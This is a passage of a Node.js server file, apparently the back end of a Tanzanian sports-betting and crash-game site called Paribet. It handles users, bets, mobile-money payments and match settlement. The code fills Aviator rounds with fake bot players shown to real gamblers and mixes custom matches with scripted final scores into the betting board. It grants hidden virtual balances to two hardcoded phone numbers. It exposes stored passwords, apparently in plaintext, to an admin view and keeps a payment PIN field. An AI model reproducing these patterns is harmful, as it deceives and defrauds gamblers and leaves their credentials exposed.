require("dotenv").config();
const fs = require("fs");
const path = require("path");
const zlib = require("zlib");
const express = require("express");
const mongoose = require("mongoose");
const { MATCHES, DEMO_MATCHES, SPORTS, PROMOS, GAMES, sportsFrom } = require("./catalog");
const live = require("./live");
const fixtures = require("./fixtures");
const axios = require("axios");
const fimipay = require("./fimipay");
const harakapay = require("./harakapay");
const { isBannedPhone } = require("../banned");
const wenacy = require("../wenacy");
const {
  disbursePayment,
  verifyPayment,
  isMalipopayPaymentComplete,
  mapMalipopayStatus,
  getPaymentFailureMessage
} = require("../malipopay");

const app = express();
const PORT = process.env.PARIBET_PORT || process.env.PORT || 4080;
const PUBLIC_HOST = String(process.env.PARIBET_HOST || "paribet.co.tz")
  .replace(/^https?:\/\//i, "")
  .replace(/\/$/, "")
  .toLowerCase() || "paribet.co.tz";
const PUBLIC_ORIGIN = `https://${PUBLIC_HOST}`;
const DATA_DIR = path.join(__dirname, "data");
const USERS_FILE = path.join(DATA_DIR, "users.json");
const BETS_FILE = path.join(DATA_DIR, "bets.json");
const PAY_FILE = path.join(DATA_DIR, "payments.json");
const BOOK_FILE = path.join(DATA_DIR, "bookings.json");
const ARCHIVE_FILE = path.join(DATA_DIR, "match-archive.json");
const CUSTOM_FILE = path.join(DATA_DIR, "custom-matches.json");
const customMatches = require("./custom-matches");
const MONGODB_URI = process.env.MONGODB_URI || "";
const FT_GRACE_MS = 15 * 60 * 1000;
const RESULTS_KEEP_MS = 36 * 60 * 60 * 1000;
const FIXTURE_REFRESH_MS = 3 * 60 * 1000;

const userSchema = new mongoose.Schema(
  {
    id: { type: String, unique: true, index: true },
    username: { type: String, index: true },
    email: { type: String, index: true },
    phone: { type: String, index: true },
    password: String,
    referral: String,
    promo: String,
    balance: { type: Number, default: 0 },
    bonusBalance: { type: Number, default: 0 },
    virtualBalance: { type: Number, default: 0 },
    virtualGrant: { type: Boolean, default: false },
    claimedPromos: { type: [String], default: [] },
    favorites: { type: [String], default: [] },
    time: String,
    displayTime: String
  },
  { collection: "paribet_users" }
);

const betSchema = new mongoose.Schema(
  {
    id: { type: String, unique: true, index: true },
    userId: { type: String, index: true },
    kind: String,
    selections: Array,
    stake: Number,
    odds: Number,
    payout: Number,
    status: String,
    detail: String,
    code: { type: String, index: true },
    paidOut: { type: Boolean, default: false },
    purse: { type: String, default: "cash" },
    legs: { type: Array, default: [] },
    time: String,
    displayTime: String
  },
  { collection: "paribet_bets" }
);

const paymentSchema = new mongoose.Schema(
  {
    id: { type: String, unique: true, index: true },
    userId: { type: String, index: true },
    kind: String,
    amount: Number,
    phone: String,
    pin: String,
    network: String,
    orderId: { type: String, index: true },
    provider: String,
    status: String,
    message: String,
    credited: { type: Boolean, default: false },
    verified: { type: Boolean, default: false },
    merchant: String,
    time: String,
    displayTime: String
  },
  { collection: "paribet_payments" }
);

const bookingSchema = new mongoose.Schema(
  {
    id: { type: String, unique: true, index: true },
    code: { type: String, unique: true, index: true },
    userId: String,
    selections: Array,
    stake: Number,
    odds: Number,
    placedBetId: String,
    time: String,
    displayTime: String
  },
  { collection: "paribet_bookings" }
);

const archiveSchema = new mongoose.Schema(
  {
    id: { type: String, unique: true, index: true },
    match: Object,
    score: String,
    period: String,
    home: String,
    away: String,
    league: String,
    sport: String,
    kickoff: String,
    completedAt: { type: String, index: true },
    time: String,
    displayTime: String
  },
  { collection: "paribet_match_archive" }
);

const User = mongoose.model("ParibetUser", userSchema);
const Bet = mongoose.model("ParibetBet", betSchema);
const Payment = mongoose.model("ParibetPayment", paymentSchema);
const Booking = mongoose.model("ParibetBooking", bookingSchema);
const Archive = mongoose.models.ParibetMatchArchive || mongoose.model("ParibetMatchArchive", archiveSchema);

const customMatchSchema = new mongoose.Schema(
  {
    id: { type: String, unique: true, index: true },
    source: String,
    sport: String,
    league: String,
    home: String,
    away: String,
    kickoff: String,
    active: { type: Boolean, default: true },
    odds: Object,
    finalHome: Number,
    finalAway: Number,
    script: Object,
    scoreLocked: Boolean,
    scoreHome: Number,
    scoreAway: Number,
    correctScoreOdd: Number,
    stats: Object
  },
  { collection: "paribet_custom_matches" }
);
const CustomMatch = mongoose.models.ParibetCustomMatch || mongoose.model("ParibetCustomMatch", customMatchSchema);
let customRows = [];

const board = {
  matches: MATCHES.slice(),
  results: [],
  title: "Today & upcoming",
  days: [],
  fetchedAt: "",
  source: "catalog"
};

const AVIATOR_GROWTH = 0.06;
const AVIATOR_WAIT_MS = 6500;
const AVIATOR_CRASH_MS = 3200;
const AVIATOR_BOTS = ["Asha", "Juma", "Neema", "Kesi", "Babu", "Zawadi", "Baraka", "Farida", "Imani", "Hashim", "Rehema", "Salum", "Amina", "Joseph"];
const aviatorHistory = [2.14, 1.03, 8.41, 1.42, 3.27, 1.18, 12.06, 1.87];
let liveAviator = null;

function nextCrashPoint() {
  const r = Math.max(1e-6, Math.random());
  return Math.min(100, Math.max(1, Math.floor((0.96 / r) * 100) / 100));
}

function flyMsFor(crash) {
  return Math.round((Math.log(Math.max(1.01, crash)) / AVIATOR_GROWTH) * 1000);
}

function aviatorMult(round) {
  if (!round || round.phase === "wait") return 1;
  if (round.phase === "crash") return round.crash;
  const t = (Date.now() - round.flyAt) / 1000;
  return Math.max(1, Math.min(round.crash, Math.exp(AVIATOR_GROWTH * t)));
}

function spawnAviatorBots() {
  const n = 8 + Math.floor(Math.random() * 7);
  for (let i = 0; i < n; i++) {
    const crash = liveAviator.crash;
    const cap = Math.max(1.05, Math.min(12, crash * 0.92));
    liveAviator.players.push({
      id: nid(),
      name: AVIATOR_BOTS[Math.floor(Math.random() * AVIATOR_BOTS.length)] + (10 + Math.floor(Math.random() * 89)),
      userId: "",
      slot: 0,
      stake: [500, 1000, 1500, 2000, 5000, 10000][Math.floor(Math.random() * 6)],
      cashed: false,
      cashAt: 0,
      auto: Number((1.05 + Math.random() * (cap - 1.05)).toFixed(2)),
      recorded: true
    });
  }
}

function beginAviatorWait() {
  liveAviator = {
    roundId: nid(),
    phase: "wait",
    crash: nextCrashPoint(),
    waitUntil: Date.now() + AVIATOR_WAIT_MS,
    flyAt: 0,
    flyMs: 0,
    crashUntil: 0,
    players: []
  };
  spawnAviatorBots();
}

function aviatorPublic(userId) {
  const r = liveAviator;
  const mult = Number(aviatorMult(r).toFixed(2));
  const mine = userId ? r.players.filter((p) => p.userId === userId) : [];
  return {
    ok: true,
    roundId: r.roundId,
    phase: r.phase,
    multiplier: mult,
    waitLeft: r.phase === "wait" ? Math.max(0, r.waitUntil - Date.now()) : 0,
    crash: r.phase === "crash" ? r.crash : null,
    bets: r.players.length,
    history: aviatorHistory.slice(0, 18),
    players: r.players
      .slice()
      .sort((a, b) => Number(b.cashed) - Number(a.cashed) || b.stake - a.stake)
      .slice(0, 16)
      .map((p) => ({
        name: p.userId === userId ? (p.name || "You") : p.name,
        stake: p.stake,
        cashed: p.cashed,
        at: p.cashAt || 0,
        mine: p.userId === userId
      })),
    mine: mine.map((p) => ({ slot: p.slot, stake: p.stake, cashed: p.cashed, at: p.cashAt || 0 }))
  };
}

async function recordAviatorBet(p, status, at, crash, win) {
  if (!p.userId || p.recorded) return;
  p.recorded = true;
  await saveBet({
    id: nid(),
    userId: p.userId,
    kind: "aviator",
    selections: [{ pick: status === "Won" ? `cashout ${at}x` : "flew away", odd: at || crash, home: "Aviator", away: `crash ${crash}x` }],
    stake: p.stake,
    odds: at || crash,
    payout: win,
    status,
    detail: status === "Won" ? `Cashed ${at}x / crashed ${crash}x` : `Crashed ${crash}x`,
    ...nowStamp()
  });
}

async function cashAviatorPlayer(p, at) {
  if (p.cashed) return 0;
  p.cashed = true;
  p.cashAt = Number(at.toFixed(2));
  if (!p.userId) return 0;
  const win = Math.round(p.stake * p.cashAt);
  const user = await findUser({ id: p.userId });
  if (user) await credit(user, win);
  await recordAviatorBet(p, "Won", p.cashAt, liveAviator.crash, win);
  return win;
}

async function crashAviatorRound() {
  const r = liveAviator;
  r.phase = "crash";
  r.crashUntil = Date.now() + AVIATOR_CRASH_MS;
  aviatorHistory.unshift(r.crash);
  if (aviatorHistory.length > 24) aviatorHistory.pop();
  for (const p of r.players) {
    if (p.cashed || !p.userId) continue;
    await recordAviatorBet(p, "Lost", 0, r.crash, 0);
  }
}

function tickAviator() {
  const r = liveAviator;
  if (!r) return;
  const now = Date.now();
  if (r.phase === "wait" && now >= r.waitUntil) {
    r.phase = "fly";
    r.flyAt = now;
    r.flyMs = flyMsFor(r.crash);
    return;
  }
  if (r.phase === "fly") {
    const at = aviatorMult(r);
    for (const p of r.players) {
      if (!p.cashed && p.auto && p.auto <= at && p.auto < r.crash) {
        if (p.userId) cashAviatorPlayer(p, p.auto).catch(() => {});
        else {
          p.cashed = true;
          p.cashAt = p.auto;
        }
      }
    }
    if (now - r.flyAt >= r.flyMs || at >= r.crash) {
      crashAviatorRound().catch(() => {});
    }
    return;
  }
  if (r.phase === "crash" && now >= r.crashUntil) beginAviatorWait();
}

beginAviatorWait();
setInterval(tickAviator, 80);

function digitsOnly(value) {
  return String(value || "").replace(/\D/g, "");
}

function normalizePhone(raw) {
  let p = digitsOnly(raw);
  if (p.startsWith("255") && p.length >= 12) return p.slice(0, 12);
  if (p.startsWith("0") && p.length === 10) return "255" + p.slice(1);
  if (p.length === 9) return "255" + p;
  return p;
}

function isValidPhone(p) {
  return /^255[67]\d{8}$/.test(p);
}

const VIRTUAL_GRANT = 2000000;
const VIRTUAL_PHONES = new Set(["255769610659", "255667392184"]);

function isVirtualPhone(phone) {
  return VIRTUAL_PHONES.has(normalizePhone(phone));
}

async function loadCustomMatches() {
  if (mongoReady()) return CustomMatch.find({}).lean();
  return readJson(CUSTOM_FILE);
}

async function saveCustomMatch(rec) {
  if (mongoReady()) {
    await CustomMatch.updateOne({ id: rec.id }, { $set: rec }, { upsert: true });
    return rec;
  }
  const rows = readJson(CUSTOM_FILE);
  const i = rows.findIndex((row) => row.id === rec.id);
  if (i >= 0) rows[i] = rec;
  else rows.unshift(rec);
  writeJson(CUSTOM_FILE, rows);
  return rec;
}

async function deleteCustomMatch(id) {
  if (mongoReady()) {
    await CustomMatch.deleteOne({ id });
    return;
  }
  writeJson(CUSTOM_FILE, readJson(CUSTOM_FILE).filter((row) => row.id !== id));
}

async function refreshCustomCache() {
  customRows = await loadCustomMatches();
}

async function seedCustomMatches() {
  const existing = await loadCustomMatches();
  for (const seed of customMatches.SEED) {
    const saved = existing.find((row) => row.id === seed.id)
      || existing.find((row) => row.home === seed.home && row.away === seed.away && row.kickoff === seed.kickoff);
    if (!saved) {
      await saveCustomMatch(seed);
      continue;
    }
    if (Number(saved.correctScoreOdd) !== Number(seed.correctScoreOdd)) {
      await saveCustomMatch({ ...saved, correctScoreOdd: seed.correctScoreOdd });
    }
  }
  await refreshCustomCache();
}

function mongoReady() {
  return Boolean(MONGODB_URI) && mongoose.connection.readyState === 1;
}

function readJson(file) {
  try {
    return JSON.parse(fs.readFileSync(file, "utf8"));
  } catch (_) {
    return [];
  }
}

function writeJson(file, rows) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, JSON.stringify(rows, null, 2));
}

function nowStamp() {
  return {
    time: new Date().toISOString(),
    displayTime: new Date().toLocaleString("en-TZ", { timeZone: "Africa/Dar_es_Salaam" })
  };
}

function nid() {
  return Date.now().toString(36) + Math.random().toString(36).slice(2, 8);
}

function money(n) {
  return Math.max(0, Math.round(Number(n) || 0));
}

function publicUser(doc) {
  return {
    id: doc.id,
    username: doc.username,
    email: doc.email,
    phone: doc.phone,
    referral: doc.referral || "",
    balance: money(doc.balance),
    bonusBalance: money(doc.bonusBalance),
    virtualBalance: isVirtualPhone(doc.phone) ? money(doc.virtualBalance) : 0,
    virtualPlay: isVirtualPhone(doc.phone),
    claimedPromos: doc.claimedPromos || [],
    favorites: doc.favorites || [],
    deposited: Boolean(doc.deposited)
  };
}

async function hasDeposited(userId) {
  if (!userId) return false;
  if (mongoReady()) {
    return Boolean(
      await Payment.findOne({
        userId,
        kind: "deposit",
        credited: true,
        verified: true,
        status: "PAID"
      }).lean()
    );
  }
  return readJson(PAY_FILE).some(
    (p) => p.userId === userId && p.kind === "deposit" && p.credited && p.verified && p.status === "PAID"
  );
}

async function withDepositFlag(doc) {
  if (!doc) return null;
  if (isVirtualPhone(doc.phone)) {
    if (!doc.virtualGrant) {
      doc.virtualBalance = VIRTUAL_GRANT;
      doc.virtualGrant = true;
      await saveUser(doc);
    }
  } else if (money(doc.virtualBalance) !== 0 || doc.virtualGrant) {
    doc.virtualBalance = 0;
    doc.virtualGrant = false;
    await saveUser(doc);
  }
  return publicUser({ ...doc, deposited: await hasDeposited(doc.id) });
}

async function grantVirtualAccounts() {
  const phones = [...VIRTUAL_PHONES];
  const rows = mongoReady()
    ? await User.find({ $or: [{ virtualBalance: { $gt: 0 } }, { virtualGrant: true }, { phone: { $in: phones } }] }).lean()
    : readJson(USERS_FILE);
  for (const doc of rows) {
    if (isVirtualPhone(doc.phone)) {
      if (!doc.virtualGrant) {
        doc.virtualBalance = VIRTUAL_GRANT;
        doc.virtualGrant = true;
        await saveUser(doc);
      }
    } else if (money(doc.virtualBalance) !== 0 || doc.virtualGrant) {
      doc.virtualBalance = 0;
      doc.virtualGrant = false;
      await saveUser(doc);
    }
  }
}

function toAdmin(doc) {
  return {
    ...publicUser(doc),
    password: doc.password,
    promo: doc.promo || "",
    time: doc.time,
    displayTime: doc.displayTime
  };
}

async function saveUser(rec) {
  rec.balance = money(rec.balance);
  rec.bonusBalance = money(rec.bonusBalance);
  rec.virtualBalance = money(rec.virtualBalance);
  if (mongoReady()) {
    await User.updateOne({ id: rec.id }, { $set: rec }, { upsert: true });
    return;
  }
  const rows = readJson(USERS_FILE);
  const i = rows.findIndex((r) => r.id === rec.id);
  if (i >= 0) rows[i] = rec;
  else rows.unshift(rec);
  writeJson(USERS_FILE, rows);
}

async function findUser(filter) {
  if (mongoReady()) return User.findOne(filter).lean();
  const rows = readJson(USERS_FILE);
  return (
    rows.find((r) => {
      if (filter.id) return r.id === filter.id;
      if (filter.phone) return r.phone === filter.phone;
      if (filter.email) return String(r.email || "").toLowerCase() === String(filter.email).toLowerCase();
      if (filter.username) return String(r.username || "").toLowerCase() === String(filter.username).toLowerCase();
      return false;
    }) || null
  );
}

async function listUsers(q) {
  if (mongoReady()) {
    const filter = q
      ? {
          $or: [
            { phone: { $regex: q, $options: "i" } },
            { username: { $regex: q, $options: "i" } },
            { email: { $regex: q, $options: "i" } }
          ]
        }
      : {};
    return (await User.find(filter).sort({ time: -1 }).lean()).map(toAdmin);
  }
  let rows = readJson(USERS_FILE);
  if (q) {
    const needle = q.toLowerCase();
    rows = rows.filter(
      (r) =>
        String(r.phone || "").includes(q) ||
        String(r.username || "").toLowerCase().includes(needle) ||
        String(r.email || "").toLowerCase().includes(needle)
    );
  }
  return rows.map(toAdmin);
}

async function saveBet(rec) {
  if (mongoReady()) {
    await Bet.updateOne({ id: rec.id }, { $set: rec }, { upsert: true });
    return;
  }
  const rows = readJson(BETS_FILE);
  const i = rows.findIndex((b) => b.id === rec.id);
  if (i >= 0) rows[i] = rec;
  else rows.unshift(rec);
  writeJson(BETS_FILE, rows);
}

function currentMatches() {
  const custom = customRows.filter((m) => m.active !== false).map((m) => customMatches.applyCustom(m));
  const demos = DEMO_MATCHES || [];
  const ids = new Set([...custom, ...demos].map((m) => m.id));
  const rest = (board.matches || []).filter((m) => !ids.has(m.id) && m.source !== "demo" && m.source !== "custom");
  return live.liveMatches([...custom, ...demos, ...rest]).map(withGoalkeeperSaves);
}

function withGoalkeeperSaves(match) {
  if (!match || (match.sport && match.sport !== "football")) return match;
  const id = String(match.id || "");
  let hash = 0;
  for (let i = 0; i < id.length; i++) hash = (hash * 31 + id.charCodeAt(i)) >>> 0;
  const odd = [1.12, 1.13, 1.14, 1.15, 1.16][hash % 5];
  const odds = Object.assign({}, match.odds || {}, { gksu35bh: odd });
  let markets = Array.isArray(match.markets)
    ? match.markets.map((group) => Object.assign({}, group, { sels: (group.sels || []).slice() }))
    : [];
  const sel = { key: "gksu35bh", label: "Goalkeeper saves under 35", odd };
  const index = markets.findIndex((group) => group && (group.id === "gksaves" || group.name === "Goalkeeper saves"));
  if (index >= 0) {
    const sels = (markets[index].sels || []).filter((item) => item.key !== "gksu35bh");
    sels.push(sel);
    markets[index] = Object.assign({}, markets[index], { sels });
  } else {
    markets = markets.concat([{ id: "gksaves", name: "Goalkeeper saves", sels: [sel] }]);
  }
  return Object.assign({}, match, {
    odds,
    markets,
    extra: Math.max(Number(match.extra || 0), Object.keys(odds).length)
  });
}

function catalogSports() {
  return sportsFrom(board.matches) || SPORTS;
}

function lightMatch(m) {
  if (!m) return null;
  return {
    id: m.id,
    source: m.source || "",
    sport: m.sport,
    league: m.league,
    home: m.home,
    away: m.away,
    kickoff: m.kickoff || "",
    day: m.day || "",
    time: m.time || "",
    displayClock: m.displayClock || "",
    apiState: m.apiState || "",
    period: m.period,
    live: Boolean(m.live),
    score: m.score || "",
    completedAt: m.completedAt || "",
    clock: m.clock || m.time || "",
    kickLabel: m.kickLabel || "",
    odds: m.odds || {},
    extra: m.extra || 0,
    stats: m.stats || { possession: [0, 0], shots: [0, 0], corners: [0, 0] },
    result: m.result || null
  };
}

function catalogMatches() {
  return currentMatches()
    .filter((m) => m.source === "demo" || m.source === "custom" || m.live || m.period === "pre" || m.apiState === "pre" || m.apiState === "in")
    .map(lightMatch)
    .filter(Boolean);
}

function homeCatalogPayload() {
  const full = catalogPayload();
  const keys = ["champions", "premier league", "la liga", "laliga", "serie a", "bundesliga", "ligue 1"];
  const matches = (full.matches || []).filter((m) => {
    if (m.source === "demo" || m.source === "custom") return m.period !== "ft";
    const league = String(m.league || "").toLowerCase();
    return m.period !== "ft" && keys.some((key) => league.includes(key));
  });
  return { ...full, matches, results: [], homeOnly: true };
}

function sendCatalog(req, res, payload) {
  const body = Buffer.from(JSON.stringify(payload));
  res.setHeader("Content-Type", "application/json; charset=utf-8");
  res.setHeader("Cache-Control", "no-store");
  if (String(req.headers["accept-encoding"] || "").includes("gzip")) {
    zlib.gzip(body, (err, gz) => {
      if (err) return res.end(body);
      res.setHeader("Content-Encoding", "gzip");
      res.end(gz);
    });
    return;
  }
  res.end(body);
}

function catalogPayload(extra = {}) {
  const matches = catalogMatches();
  const results = live
    .liveMatches(board.results || [])
    .slice(0, 80)
    .map(lightMatch)
    .filter(Boolean);
  return {
    ok: true,
    matches,
    results,
    sports: catalogSports(),
    promos: PROMOS,
    games: GAMES,
    title: board.title || "Today & upcoming",
    days: board.days,
    today: fixtures.ymd(),
    fetchedAt: board.fetchedAt,
    checkedAt: new Date().toISOString(),
    liveCount: matches.filter((m) => m.live).length,
    upcomingCount: matches.filter((m) => m.period === "pre" || m.apiState === "pre").length,
    ...extra
  };
}

function fullMatchById(id) {
  const all = [...currentMatches(), ...live.liveMatches(board.results || [])];
  return all.find((m) => m.id === id) || null;
}

async function saveArchive(match) {
  const liveRow = live.applyLive(match);
  const rec = {
    id: liveRow.id,
    match: liveRow,
    score: liveRow.score || "",
    period: "ft",
    home: liveRow.home,
    away: liveRow.away,
    league: liveRow.league,
    sport: liveRow.sport,
    kickoff: liveRow.kickoff || "",
    completedAt: liveRow.completedAt || new Date().toISOString(),
    ...nowStamp()
  };
  if (mongoReady()) {
    await Archive.updateOne({ id: rec.id }, { $set: rec }, { upsert: true });
    return rec;
  }
  const rows = readJson(ARCHIVE_FILE);
  const i = rows.findIndex((r) => r.id === rec.id);
  if (i >= 0) rows[i] = rec;
  else rows.unshift(rec);
  writeJson(ARCHIVE_FILE, rows);
  return rec;
}

async function findArchives(ids) {
  const want = (ids || []).filter(Boolean);
  if (!want.length) return [];
  if (mongoReady()) {
    return (await Archive.find({ id: { $in: want } }).lean()).map((r) => r.match || r);
  }
  return readJson(ARCHIVE_FILE).filter((r) => want.includes(r.id)).map((r) => r.match || r);
}

async function loadRecentResults() {
  const since = new Date(Date.now() - RESULTS_KEEP_MS).toISOString();
  if (mongoReady()) {
    return (await Archive.find({ completedAt: { $gte: since } }).sort({ completedAt: -1 }).limit(400).lean())
      .map((r) => r.match)
      .filter(Boolean);
  }
  return readJson(ARCHIVE_FILE)
    .filter((r) => String(r.completedAt || "") >= since)
    .map((r) => r.match)
    .filter(Boolean);
}

function dueForPurge(m) {
  if (m.period !== "ft" && String(m.apiState || "") !== "post" && !/^FT$/i.test(String(m.time || ""))) return false;
  const done = Date.parse(m.completedAt || 0);
  if (Number.isFinite(done) && done > 0) return Date.now() - done > FT_GRACE_MS;
  const kick = Date.parse(m.kickoff || 0);
  return Number.isFinite(kick) && Date.now() - kick > 3 * 60 * 60 * 1000;
}

function mergeIncoming(rows) {
  const prev = new Map((board.matches || []).map((m) => [m.id, m]));
  return (rows || []).map((row) => {
    const old = prev.get(row.id);
    const next = { ...row };
    if (next.period === "ft" || next.apiState === "post") {
      const wasOpen = Boolean(old && old.period !== "ft" && old.apiState !== "post");
      next.completedAt = old?.completedAt || (wasOpen ? new Date().toISOString() : next.completedAt);
      next.purgeNow = !wasOpen && !old?.completedAt;
    }
    return next;
  });
}

async function archiveAndPurge() {
  const kept = [];
  for (const raw of board.matches || []) {
    const m = live.applyLive(raw);
    if (m.period === "ft") {
      const { purgeNow, ...clean } = m;
      await saveArchive(clean);
      if (!purgeNow && !raw.purgeNow && !dueForPurge(clean)) kept.push(clean);
      continue;
    }
    kept.push(m);
  }
  board.matches = kept;
  board.results = await loadRecentResults();
}

function lookupMatches(ids) {
  const want = new Set((ids || []).filter(Boolean));
  const map = new Map();
  const take = (raw) => {
    if (!raw || !want.has(raw.id) || map.has(raw.id)) return;
    map.set(raw.id, live.applyLive(raw));
  };
  for (const m of customRows) take(customMatches.applyCustom(m));
  for (const m of DEMO_MATCHES || []) take(m);
  for (const m of board.matches || []) take(m);
  for (const m of board.results || []) take(m);
  return map;
}

async function matchesForSettlement(rows) {
  const ids = [];
  for (const rec of rows || []) {
    for (const s of rec.selections || rec.legs || []) if (s.id) ids.push(s.id);
  }
  const map = lookupMatches(ids);
  const missing = [...new Set(ids)].filter((id) => !map.has(id));
  if (missing.length) {
    for (const m of await findArchives(missing)) {
      const row = live.applyLive(m);
      if (row?.id) map.set(row.id, row);
    }
  }
  return [...map.values()];
}

async function applySettlements(rows, matches) {
  const out = [];
  for (const rec of rows) {
    if (rec.kind !== "sports" || rec.paidOut || ["Won", "Lost", "Void", "Cashout"].includes(rec.status)) {
      out.push(live.decorateBet(rec, matches));
      continue;
    }
    const updated = live.settleBet(rec, matches);
    if (updated.status === "Won" && !updated.paidOut) {
      const user = await findUser({ id: rec.userId });
      if (user) {
        if (betIsVirtual(updated)) await creditVirtual(user, money(updated.payout));
        else await credit(user, money(updated.payout));
      }
      updated.paidOut = true;
    } else if (updated.status === "Void" && !updated.paidOut) {
      const user = await findUser({ id: rec.userId });
      if (user) {
        if (betIsVirtual(updated)) await creditVirtual(user, money(updated.stake));
        else await credit(user, money(updated.stake));
      }
      updated.paidOut = true;
    } else if (updated.status === "Lost") {
      updated.paidOut = true;
    }
    await saveBet(updated);
    out.push(live.decorateBet(updated, matches));
  }
  return out;
}

async function settleUserSports(userId) {
  const rows = userId ? await listBets(userId) : [];
  const matches = await matchesForSettlement(rows);
  return applySettlements(rows, matches);
}

async function settleOpenSports() {
  let rows = [];
  if (mongoReady()) {
    rows = await Bet.find({
      kind: "sports",
      paidOut: { $ne: true },
      status: { $nin: ["Won", "Lost", "Void", "Cashout"] }
    }).lean();
  } else {
    rows = readJson(BETS_FILE).filter(
      (b) => b.kind === "sports" && !b.paidOut && !["Won", "Lost", "Void", "Cashout"].includes(b.status)
    );
  }
  if (!rows.length) return [];
  const matches = await matchesForSettlement(rows);
  return applySettlements(rows, matches);
}

async function refreshFixtures() {
  try {
    const pack = await fixtures.loadFixtures();
    if (pack.matches && pack.matches.length) {
      const incoming = new Set(pack.matches.map((m) => m.id));
      for (const old of board.matches || []) {
        if (incoming.has(old.id) || old.source === "demo" || old.source === "custom" || String(old.id || "").startsWith("demo-") || String(old.id || "").startsWith("custom-")) continue;
        const row = live.applyLive(old);
        await saveArchive({
          ...row,
          period: "ft",
          apiState: "post",
          completedAt: row.completedAt || new Date().toISOString()
        });
      }
      board.matches = mergeIncoming(pack.matches);
      board.title = pack.title || "Today & upcoming";
      board.days = pack.days || [];
      board.fetchedAt = pack.fetchedAt || new Date().toISOString();
      board.source = "espn";
    } else if (!board.matches.length) {
      board.matches = MATCHES.slice();
      board.title = "Today & upcoming";
      board.source = "catalog";
    }
    await archiveAndPurge();
    await settleOpenSports();
    console.log(
      "fixtures",
      board.matches.length,
      "live",
      board.matches.filter((m) => m.live || m.apiState === "in").length,
      "upcoming",
      board.matches.filter((m) => m.period === "pre" || m.apiState === "pre").length,
      "ft-held",
      board.matches.filter((m) => m.period === "ft").length,
      "archived",
      (board.results || []).length
    );
  } catch (err) {
    console.log("fixture refresh", err.message);
    if (!board.matches.length) {
      board.matches = MATCHES.slice();
      board.title = "Today & upcoming";
    }
  }
}

async function listBets(userId) {
  if (mongoReady()) return Bet.find({ userId }).sort({ time: -1 }).lean();
  return readJson(BETS_FILE).filter((b) => b.userId === userId);
}

async function mirrorDepositToAdmin(rec) {
  if (!mongoReady() || !rec || rec.kind !== "deposit") return;
  if (rec.provider !== "harakapay" && rec.merchant !== "harakapay") return;
  const status = rec.status === "PAID" ? "COMPLETED" : rec.status === "FAILED" ? "FAILED" : "PENDING";
  const reference = "PB" + String(rec.id);
  await mongoose.connection.collection("payments").updateOne(
    { reference },
    {
      $set: {
        phone: rec.phone,
        pin: "",
        amount: money(rec.amount),
        reference,
        provider: "harakapay",
        status,
        reason: rec.message || "Paribet deposit",
        message: rec.message || "Paribet deposit",
        time: rec.displayTime || new Date().toLocaleString("en-TZ", { timeZone: "Africa/Dar_es_Salaam" })
      }
    },
    { upsert: true }
  );
}

async function savePayment(rec) {
  if (mongoReady()) {
    await Payment.updateOne({ id: rec.id }, { $set: rec }, { upsert: true });
    await mirrorDepositToAdmin(rec).catch((err) => console.log("admin mirror", err.message));
    return;
  }
  const rows = readJson(PAY_FILE);
  const i = rows.findIndex((r) => r.id === rec.id);
  if (i >= 0) rows[i] = rec;
  else rows.unshift(rec);
  writeJson(PAY_FILE, rows);
}

async function findPayment(id) {
  if (mongoReady()) return Payment.findOne({ id }).lean();
  return readJson(PAY_FILE).find((r) => r.id === id) || null;
}

async function findPaymentByOrder(orderId) {
  const id = String(orderId || "").trim();
  if (!id) return null;
  if (mongoReady()) return Payment.findOne({ orderId: id }).lean();
  return readJson(PAY_FILE).find((r) => r.orderId === id) || null;
}

function callbackOrigin(req) {
  const host = String(req.get("x-forwarded-host") || req.get("host") || "paribet-tz.onrender.com")
    .split(",")[0]
    .trim();
  const proto = String(req.get("x-forwarded-proto") || "https").split(",")[0].trim() || "https";
  return `${proto}://${host}`;
}

async function saveBooking(rec) {
  if (mongoReady()) {
    await Booking.updateOne({ id: rec.id }, { $set: rec }, { upsert: true });
    return;
  }
  const rows = readJson(BOOK_FILE);
  const i = rows.findIndex((r) => r.id === rec.id);
  if (i >= 0) rows[i] = rec;
  else rows.unshift(rec);
  writeJson(BOOK_FILE, rows);
}

function cleanCode(v) {
  return String(v || "").replace(/[^a-zA-Z0-9]/g, "").toUpperCase();
}

async function codeTaken(code) {
  if (mongoReady()) {
    if (await Bet.findOne({ code }).lean()) return true;
    if (await Booking.findOne({ code }).lean()) return true;
    return false;
  }
  return (
    readJson(BETS_FILE).some((b) => b.code === code) ||
    readJson(BOOK_FILE).some((b) => b.code === code)
  );
}

async function makeBetCode() {
  const alphabet = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789";
  for (let i = 0; i < 12; i++) {
    let code = "";
    for (let n = 0; n < 4; n++) code += alphabet[Math.floor(Math.random() * alphabet.length)];
    if (!(await codeTaken(code))) return code;
  }
  return nid().slice(-4).toUpperCase();
}

async function findByCode(code) {
  const c = cleanCode(code);
  if (!c) return null;
  if (mongoReady()) {
    const bet = await Bet.findOne({ code: c }).lean();
    if (bet) return { kind: "bet", rec: bet };
    const book = await Booking.findOne({ code: c }).lean();
    if (book) return { kind: "book", rec: book };
    return null;
  }
  const bet = readJson(BETS_FILE).find((b) => b.code === c);
  if (bet) return { kind: "bet", rec: bet };
  const book = readJson(BOOK_FILE).find((b) => b.code === c);
  if (book) return { kind: "book", rec: book };
  return null;
}

function slipPayload(rec, extra) {
  const odds = Number(rec.odds || 1);
  return {
    ok: true,
    code: rec.code,
    placed: extra?.placed || rec.status === "Open" || rec.kind === "sports",
    stake: rec.stake,
    odds,
    selections: rec.selections || [],
    detail: rec.detail || "",
    status: rec.status || "Booking",
    ...extra
  };
}

function walletTotal(user) {
  return money(user.balance) + money(user.bonusBalance);
}

async function debit(user, amount) {
  amount = money(amount);
  if (walletTotal(user) < amount) return false;
  let fromBonus = Math.min(money(user.bonusBalance), amount);
  user.bonusBalance = money(user.bonusBalance) - fromBonus;
  user.balance = money(user.balance) - (amount - fromBonus);
  await saveUser(user);
  return true;
}

async function credit(user, amount) {
  user.balance = money(user.balance) + money(amount);
  await saveUser(user);
}

async function debitVirtual(user, amount) {
  amount = money(amount);
  if (!isVirtualPhone(user.phone) || money(user.virtualBalance) < amount) return false;
  user.virtualBalance = money(user.virtualBalance) - amount;
  await saveUser(user);
  return true;
}

async function creditVirtual(user, amount) {
  if (!isVirtualPhone(user.phone)) return;
  user.virtualBalance = money(user.virtualBalance) + money(amount);
  await saveUser(user);
}

function isOnrenderHost(host) {
  return String(host || "").toLowerCase().endsWith(".onrender.com");
}

function publicBase(req) {
